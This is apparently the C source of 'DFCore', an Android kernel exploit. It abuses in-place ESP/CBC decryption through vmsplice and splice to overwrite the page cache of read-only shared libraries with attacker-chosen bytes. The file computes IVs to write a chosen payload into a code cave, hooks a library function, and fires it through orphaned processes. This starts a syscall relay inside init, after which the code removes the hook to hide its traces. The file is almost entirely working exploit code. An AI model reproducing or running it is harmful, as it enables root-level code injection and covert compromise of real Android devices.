#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "aes256.h"
#include "payload.h"


static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint8_t  g_aes_key[32];
static uint32_t g_seq = 1;
/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * When kernel CBC-decrypts: plaintext = AES_DEC(key, ciphertext) XOR IV
 *   = AES_DEC(key, old_content) XOR IV
 *   = AES_DEC(key, old_content) XOR (AES_DEC(key, old_content) XOR desired)
 *   = desired
 */
static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16], uint8_t iv[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

/* Send one CBC write.
 * ESP layout: SPI(4) + Seq(4) + IV(16) + ciphertext==file_page(16) = 40 bytes.
 * sk_send: connected UDP socket, created once by patch_file_cbc and reused across writes.
 */
static int do_one_write_cbc(int pipe_rd, int pipe_wr, int sk_send, int file_fd, off_t offset,
                            const uint8_t iv[16]) {
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(g_seq++);
    memcpy(hdr + 8, iv, 16);

    struct iovec iov = {.iov_base = hdr, .iov_len = 24};
    if (vmsplice(pipe_wr, &iov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice hdr failed: %s\n", strerror(errno)); return -1;
    }

    /* The other 16 bytes of the datagram are the file's own page, spliced
     * straight from the page cache. This is the whole trick: the ciphertext
     * the kernel is asked to decrypt IS the content currently on disk, so
     * the CBC output is DEC(key, old) ^ iv, and iv was chosen as
     * DEC(key, old) ^ desired. The decrypt therefore writes exactly the
     * bytes we want, in place, without ever opening the file for writing.
     *
     * Getting here with only the 24-byte header in the pipe makes splice
     * return 24 and the datagram is never sent - which is why this call
     * must come before the splice to the socket. */
    off_t off = offset;
    ssize_t sp = splice(file_fd, &off, pipe_wr, NULL, 16, SPLICE_F_MOVE);
    if (sp != 16) {
        printf("splice file->pipe: %zd expected 16 (off=0x%lx): %s\n",
               sp, (unsigned long)offset, strerror(errno));
        return -1;
    }

    ssize_t s = splice(pipe_rd, NULL, sk_send, NULL, 40, 0);
    if (s != 40) { printf("splice pipe->udp: %zd expected 40\n", s); return -1; }
    return 0;
}

/* Patch len bytes of payload into file starting at file offset foff.
 * Writes in 16-byte CBC blocks.
 * len must be a multiple of 16.
 */
int dfcore_patch_file_cbc(const char *path, const char *payload, size_t len,
                      size_t foff) {
    if (len % 16 != 0) {
        printf("patch_file_cbc: len=%zu not multiple of 16\n", len);
        return -1;
    }

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) { printf("socket failed: %s\n", strerror(errno)); return -1; }
    int opt = 1;
    setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0)
        printf("bind port %d failed: %s\n", g_sender_port, strerror(errno));
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sk_send); return -1;
    }

    int file_fd = -1;
    file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            printf("open %s failed: %s\n", path, strerror(errno));
            close(sk_send); return -1;
        }

    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        close(file_fd);
        close(sk_send);
        return -1;
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off_t off = (off_t)(foff + i * 16);
        uint8_t old_content[16] = {0};

        /* The IV is derived from the bytes currently on disk: for a CBC
         * decrypt the kernel computes plaintext = DEC(key, ct) ^ iv, so
         * choosing iv = DEC(key, old) ^ desired makes the write land
         * exactly on the desired 16 bytes without ever opening the file
         * for writing. */
        if (pread(file_fd, old_content, 16, off) != 16) {
            printf("pread %s at 0x%lx failed: %s\n", path, (long)off, strerror(errno));
            rc = -1;
            break;
        }

        uint8_t iv[16];
        compute_iv(old_content, (const uint8_t *)payload + i * 16, iv);

        if (do_one_write_cbc(pfd[0], pfd[1], sk_send, file_fd, off, iv) < 0) {
            rc = -1;
            break;
        }
    }

    close(pfd[0]); close(pfd[1]);
    close(file_fd);
    close(sk_send);
    if (rc == 0) printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    return rc;
}

/* ── DFCore 载荷注册（符号由各个载荷 .S 文件导出）──────────────── */
extern char relay_data[], relay_end[];
extern uint32_t relay_len;
extern char relay_start[];
extern char frame_first_inst_copy[];
extern char frame_end[];






int dfcore_find_hook_target(const char *lib, const char *sym,
                            uint64_t *hook, uint64_t *payload,
                            uint32_t *first_insn, size_t shellcode_size);


void dfcore_trigger_orphan(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
}

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len) {
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

/* ═══════════════════════════════════════════════════════════════════════
 * DFCore 通用注入入口
 * ═══════════════════════════════════════════════════════════════════════ */

/* 载荷表：新增载荷只需在这里加一项（非 const：运行时填充偏移） */
static struct df_payload g_payloads[] = {
    {
        .name           = "relay",
        .data           = (const uint8_t *)relay_data,
        .len            = 0,                 /* 运行时由 relay_len 填 */
        .entry_off      = 0,                 /* 运行时计算 */
        .saved_insn_off = 0,                 /* 运行时计算 */
        .jmp_back_off   = 0,                 /* 运行时计算 */
        .arg_off        = 0,                 /* 本载荷无参数 */
        .arg_max        = 0,
        .arg_data       = NULL,
        .arg_len        = 0,
    },
};
#define PAYLOAD_COUNT ((int)(sizeof(g_payloads) / sizeof(g_payloads[0])))

/* 初始化载荷描述符：填充 _len/_start/_first_inst_copy 的实际偏移 */
static void init_payloads(void) {
    /* 只有编译期无法确定的偏移才需要在运行时填：这些符号来自 .S 文件 */
    g_payloads[0].len            = relay_len;
    g_payloads[0].entry_off      = (uint32_t)((uintptr_t)relay_start - (uintptr_t)relay_data);
    g_payloads[0].saved_insn_off = (uint32_t)((uintptr_t)frame_first_inst_copy - (uintptr_t)relay_data);
    /* 跳回槽是 frame_end 之前的最后 4 字节，与 worker 放在哪里无关 */
    g_payloads[0].jmp_back_off   = (uint32_t)((uintptr_t)frame_end - (uintptr_t)relay_data) - 4;
    g_payloads[0].arg_off        = 0;   /* relay 无参数 */
}

/* 按名字查找载荷 */
static struct df_payload *find_payload(const char *name) {
    for (int i = 0; i < PAYLOAD_COUNT; i++)
        if (strcmp(g_payloads[i].name, name) == 0) return &g_payloads[i];
    return NULL;
}

static void usage(const char *argv0) {
    fprintf(stderr,
        "DFCore — generic page-cache injector for Android\n"
        "\n"
        "usage: %s <payload> [options]\n"
        "\n"
        "payloads:\n"
        "  relay            start the syscall relay on @dfi_init\n"
        "  probe            report code-cave sizes, do not inject\n"
        "\n"
        "options:\n"
        "  --spi N          Security Parameter Index\n"
        "  --aes-key HEX    32-byte AES key as 64 hex chars\n"
        "\n",
        argv0);
}

/* 解析并保存 ESP 参数 */
static int setup(int argc, char **argv, const char **payload_name) {
    int encap_port = 0, sender_port = 0;
    uint32_t spi = 0;
    uint8_t aes_key[32];
    int have_aes = 0;
    int do_revert = 0;

    *payload_name = NULL;

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--encap-port") && i + 1 < argc)      encap_port = atoi(argv[++i]);
        else if (!strcmp(a, "--sender-port") && i + 1 < argc) sender_port = atoi(argv[++i]);
        else if (!strcmp(a, "--spi") && i + 1 < argc)         spi = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(a, "--aes-key") && i + 1 < argc)     have_aes = hex_to_bytes(argv[++i], aes_key, sizeof(aes_key)) == 0;
        else if (!strcmp(a, "--revert")) {
            /* 恢复信息（原指令、trampoline 原字节）只存在于注入进程
             * 的内存里，进程一退出就没了。另一个进程跑 --revert 时
             * 无从知道要写回什么，所以这个开关无法在不持久化状态
             * 的前提下实现。明确拒绝，而不是假装成功。 */
            fprintf(stderr,
                "--revert is not available: the restore state does not "
                "survive the injecting process.\n"
                "To undo an injection, reboot the device (the patch lives "
                "only in the page cache).\n");
            return 3;
        }
        else if (a[0] != '-' && !*payload_name)                *payload_name = a;
        else { usage(argv[0]); return 2; }
    }

    if (do_revert) return 0;

    if (!*payload_name) { usage(argv[0]); return 2; }
    if (strcmp(*payload_name, "probe") != 0) {
        if (!encap_port || !sender_port || !spi || !have_aes) {
            fprintf(stderr, "missing ESP parameters\n");
            usage(argv[0]);
            return 2;
        }
    }

    g_encap_port  = encap_port;
    g_sender_port = sender_port;
    g_spi         = spi;
    g_seq         = 1;
    memcpy(g_aes_key, aes_key, 32);

    printf("=== setup ===\n");
    printf("payload: %s\n", *payload_name);
    printf("encap port: %d  sender port: %d  spi: 0x%x\n",
           encap_port, sender_port, spi);
    return 0;
}

static int do_probe(void) {
    struct df_cave_info info[4];
    int n = df_probe(info, 4);
    printf("\n=== code cave report ===\n");
    for (int i = 0; i < n; i++) {
        if (info[i].found)
            printf("  %-28s hook=0x%-8lx cave=0x%-8lx (>=%u bytes)\n",
                   info[i].lib, (unsigned long)info[i].hook_off,
                   (unsigned long)info[i].cave_off, info[i].cave_size);
        else
            printf("  %-28s no usable cave\n", info[i].lib);
    }
    return 0;
}

static int exploit(const struct df_payload *p) {
    printf("\n=== inject ===\n");

    struct df_inject_result res;
    memset(&res, 0, sizeof(res));
    int rc = df_inject(p, &res);
    if (rc != DF_OK) {
        printf("inject: FAILED (code %d)\n", rc);
        return 3;
    }

    printf("\n=== trigger ===\n");
    usleep(500000);
    dfcore_trigger_orphan();

    /* relay 的存活标记：/dev/.dfr 由载荷在 init 子进程里创建。
     *
     * 一旦确认载荷已经跑起来，立刻把 trampoline 和 cave 还原。
     * 原因：hook 是永久性的页缓存改写，所有映射了该 .so 的进程都会
     * 命中。虽然自查很快（先 tid 后 uid，绝大多数一次 syscall 就返回），
     * 但被 hook 的是高频函数时仍是不必要的开销。载荷已经 fork 出去，
     * 还原后它继续运行，不受影响。
     *
     * 残留窗口 = 本次轮询间隔 + 还原耗时（约两次 ESP 写入）。 */
    printf("waiting for relay readiness marker /dev/.dfr.rd ...\n");
    for (int i = 0; i < 500; i++) {
        if (access("/dev/.dfr.rd", F_OK) == 0) {
            printf("payload: ACTIVE (relay listening on @dfi_init)\n");
            /* 到这里子进程已阻塞在 accept()，不再执行 cave 里的代码，
             * 还原是安全的，不会改写正在执行的指令页。 */
            printf("restoring patched pages...\n");
            df_revert();
            printf("restore: done (hook removed, relay keeps running)\n");
            return 0;
        }
        usleep(20000);
    }
    /* 超时：区分两种失败，便于定位 */
    if (access("/dev/.dfr", F_OK) == 0)
        printf("timeout: framework fired but relay never listened (bind/listen failed)\n");
    else
        printf("timeout: hook never fired (check logcat/dmesg)\n");
    printf("hook left in place; nothing was restored\n");
    return 1;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);

    const char *payload_name = NULL;
    int rc = setup(argc, argv, &payload_name);
    if (rc != 0) return rc;

    init_payloads();

    /* setup() 成功返回时 payload_name 一定非空；保留判空是为了让这个
     * 假设在将来改动时立刻炸在显眼的地方，而不是解引用空指针。 */
    if (!payload_name) { usage(argv[0]); return 2; }

    if (!strcmp(payload_name, "probe")) return do_probe();

    const struct df_payload *p = find_payload(payload_name);
    if (!p) {
        fprintf(stderr, "unknown payload: %s\n", payload_name);
        usage(argv[0]);
        return 2;
    }

    rc = exploit(p);
    return rc;
}
